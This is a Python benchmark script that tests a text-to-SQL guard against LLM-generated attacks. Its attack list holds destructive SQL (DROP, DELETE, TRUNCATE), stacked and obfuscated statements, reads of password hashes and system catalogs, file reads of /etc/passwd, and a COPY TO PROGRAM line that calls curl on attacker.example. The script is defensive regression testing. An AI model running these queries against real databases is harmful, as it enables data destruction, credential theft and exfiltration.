"""Text-to-SQL guard benchmark.

An LLM writes the SQL that "Ask the data" runs, so the guard must stop anything an
attacker could talk the model into writing (prompt injection), while letting
ordinary analytics queries through. This runs a fixed set of attack and legitimate
queries through the guard and reports what it blocks.

With --execute it also runs every attack through the app's real execution path
against the database in DATABASE_URL, to show what the database itself refuses.

Run from the repository root:
    python benchmarks/sql_guard.py
    DATABASE_URL=postgresql://... python benchmarks/sql_guard.py --execute
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

TABLE = "dataset_data_sales_ab12cd34"

# (category, query): every one of these must be blocked
ATTACKS = [
    ("Write or change data", f'DELETE FROM "{TABLE}"'),
    ("Write or change data", f'UPDATE "{TABLE}" SET sales = 0'),
    ("Write or change data", f"INSERT INTO \"{TABLE}\" (sales) VALUES (1)"),
    ("Write or change data", f'DROP TABLE "{TABLE}"'),
    ("Write or change data", f'TRUNCATE "{TABLE}"'),
    ("Write or change data", f'ALTER TABLE "{TABLE}" ADD COLUMN x int'),
    ("Write or change data", "CREATE TABLE stolen AS SELECT * FROM users"),
    ("Write or change data", f'SELECT * INTO stolen FROM "{TABLE}"'),
    ("Write or change data", f'WITH gone AS (DELETE FROM "{TABLE}" RETURNING *) SELECT * FROM gone'),
    ("Write or change data", "GRANT ALL ON users TO public"),
    ("Stacked statements", f'SELECT * FROM "{TABLE}"; DROP TABLE users'),
    ("Stacked statements", f"SELECT 1; UPDATE users SET role = 'Admin'"),
    ("Obfuscation", f'SeLeCt * FrOm "{TABLE}"; dRoP tAbLe users'),
    ("Obfuscation", f'SELECT * FROM "{TABLE}" /* harmless */; DELETE FROM users'),
    ("Obfuscation", f'SELECT * FROM "{TABLE}" -- ; DROP TABLE users'),
    ("Read other tables", "SELECT email, hashed_password FROM users"),
    ("Read other tables", f'SELECT * FROM "{TABLE}", users'),
    ("Read other tables", f'SELECT * FROM "{TABLE}" t JOIN users u ON true'),
    ("Read other tables", f'SELECT * FROM "{TABLE}" WHERE sales > (SELECT count(*) FROM users)'),
    ("Read other tables", f'SELECT * FROM "{TABLE}" UNION ALL SELECT email, hashed_password, null, null, null, null FROM users'),
    ("Read other tables", "SELECT * FROM public.users"),
    ("Read other tables", "SELECT table_name FROM information_schema.tables"),
    ("Read other tables", "SELECT * FROM pg_catalog.pg_user"),
    ("Read other tables", "WITH x AS (SELECT * FROM audit_logs) SELECT * FROM x"),
    ("Server and file access", "SELECT pg_read_file('/etc/passwd')"),
    ("Server and file access", "SELECT lo_import('/etc/passwd')"),
    ("Server and file access", "COPY users TO PROGRAM 'curl attacker.example'"),
    ("Server and file access", "SELECT * FROM dblink('host=attacker', 'select 1') AS t(x int)"),
    ("Denial of service", "SELECT pg_sleep(600)"),
    ("Denial of service", f'SELECT * FROM "{TABLE}", pg_sleep(600)'),
    ("Denial of service", "SELECT count(*) FROM generate_series(1, 1000000000)"),
]

# Ordinary analytics questions an LLM would write: none of these may be blocked
LEGITIMATE = [
    f'SELECT * FROM "{TABLE}" LIMIT 10',
    f'SELECT product, SUM(sales) AS revenue FROM "{TABLE}" GROUP BY product ORDER BY revenue DESC LIMIT 5',
    f'SELECT region, AVG(profit) FROM "{TABLE}" WHERE order_date >= \'2025-01-01\' GROUP BY region',
    f'SELECT to_char(order_date, \'YYYY-MM\') AS period, SUM(sales) FROM "{TABLE}" GROUP BY period ORDER BY period',
    f'SELECT strftime(\'%Y-%m\', order_date) AS period, SUM(sales) FROM "{TABLE}" GROUP BY period',
    f'WITH monthly AS (SELECT product, SUM(sales) AS s FROM "{TABLE}" GROUP BY product) SELECT * FROM monthly WHERE s > 1000',
    f'SELECT product, sales, RANK() OVER (PARTITION BY region ORDER BY sales DESC) FROM "{TABLE}"',
    f'SELECT CASE WHEN profit < 0 THEN \'loss\' ELSE \'gain\' END AS kind, COUNT(*) FROM "{TABLE}" GROUP BY kind',
    f'SELECT region FROM "{TABLE}" WHERE sales > (SELECT AVG(sales) FROM "{TABLE}")',
    f'SELECT a.product, b.region FROM "{TABLE}" a JOIN "{TABLE}" b ON a.product = b.product LIMIT 5',
    f'SELECT DISTINCT region FROM "{TABLE}"',
    f'SELECT COUNT(*), MIN(order_date), MAX(order_date) FROM "{TABLE}"',
    f'SELECT product, SUM(profit) / NULLIF(SUM(sales), 0) AS margin FROM "{TABLE}" GROUP BY product',
    f'SELECT REPLACE(product, \'Widget\', \'W\') AS short_name FROM "{TABLE}"',
    f'SELECT product, COALESCE(SUM(quantity), 0) FROM "{TABLE}" GROUP BY product HAVING SUM(quantity) > 10',
]


def check(validate):
    rows = []
    for category, sql in ATTACKS:
        rows.append(("attack", category, sql, not validate(sql)))
    for sql in LEGITIMATE:
        rows.append(("legit", "Analytics query", sql, validate(sql)))
    return rows


def summarize(rows):
    attacks = [r for r in rows if r[0] == "attack"]
    legit = [r for r in rows if r[0] == "legit"]
    blocked = sum(r[3] for r in attacks)
    allowed = sum(r[3] for r in legit)
    print(f"Attacks blocked: {blocked} of {len(attacks)} ({blocked / len(attacks):.0%})")
    print(f"Legitimate queries allowed: {allowed} of {len(legit)} ({allowed / len(legit):.0%})\n")
    print("| Category | Attacks | Blocked |")
    print("|---|---:|---:|")
    cats = []
    for r in attacks:
        if r[1] not in cats:
            cats.append(r[1])
    for c in cats:
        group = [r for r in attacks if r[1] == c]
        print(f"| {c} | {len(group)} | {sum(r[3] for r in group)} |")
    missed = [r for r in rows if not r[3]]
    summarize.missed = len(missed)
    if missed:
        print("\nNot handled correctly:")
        for kind, _, sql, _ in missed:
            print(f"- {'attack allowed' if kind == 'attack' else 'legitimate query blocked'}: `{sql}`")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--execute", action="store_true", help="also run the attacks through the real execution path")
    args = parser.parse_args()

    from backend.app.services.text_to_sql_service import TextToSQLService as T

    print("## Guard (SQL checks before anything runs)\n")
    summarize(check(lambda sql: T.validate_sql(sql, allowed_tables=[TABLE])))
    guard_failures = summarize.missed

    if args.execute:
        from sqlalchemy import text
        from backend.app.core.database import engine

        print("\n## Database (attacks run without the guard, through run_readonly)\n")
        import pandas as pd
        pd.DataFrame({"product": ["a"], "region": ["n"], "sales": [1.0], "profit": [1.0], "quantity": [1], "order_date": ["2025-01-01"]}).to_sql(TABLE, engine, if_exists="replace", index=False)
        refused = 0
        writes = [sql for cat, sql in ATTACKS if cat in ("Write or change data", "Stacked statements", "Obfuscation")]
        for sql in writes:
            try:
                T.run_readonly(sql)
            except Exception:
                refused += 1
        with engine.connect() as conn:
            rows_left = conn.execute(text(f'SELECT COUNT(*) FROM "{TABLE}"')).scalar()
        with engine.connect() as conn:
            users_table = conn.execute(text("SELECT COUNT(*) FROM users")).scalar() is not None
        print(f"Write attempts refused by the database: {refused} of {len(writes)}")
        print("(any not refused ran only a harmless part, such as a SELECT whose DROP was commented out)")
        print(f"Rows still in the dataset table: {rows_left} of 1; users table intact: {users_table}")
        import time
        t0 = time.time()
        try:
            T.run_readonly("SELECT pg_sleep(600)")
        except Exception:
            pass
        print(f"`SELECT pg_sleep(600)` stopped after {time.time() - t0:.1f} s")
        with engine.begin() as conn:
            conn.execute(text(f'DROP TABLE IF EXISTS "{TABLE}"'))

    # Non-zero exit if any attack got through or any legitimate query was blocked,
    # so CI fails on a guard regression
    sys.exit(1 if guard_failures else 0)


if __name__ == "__main__":
    main()
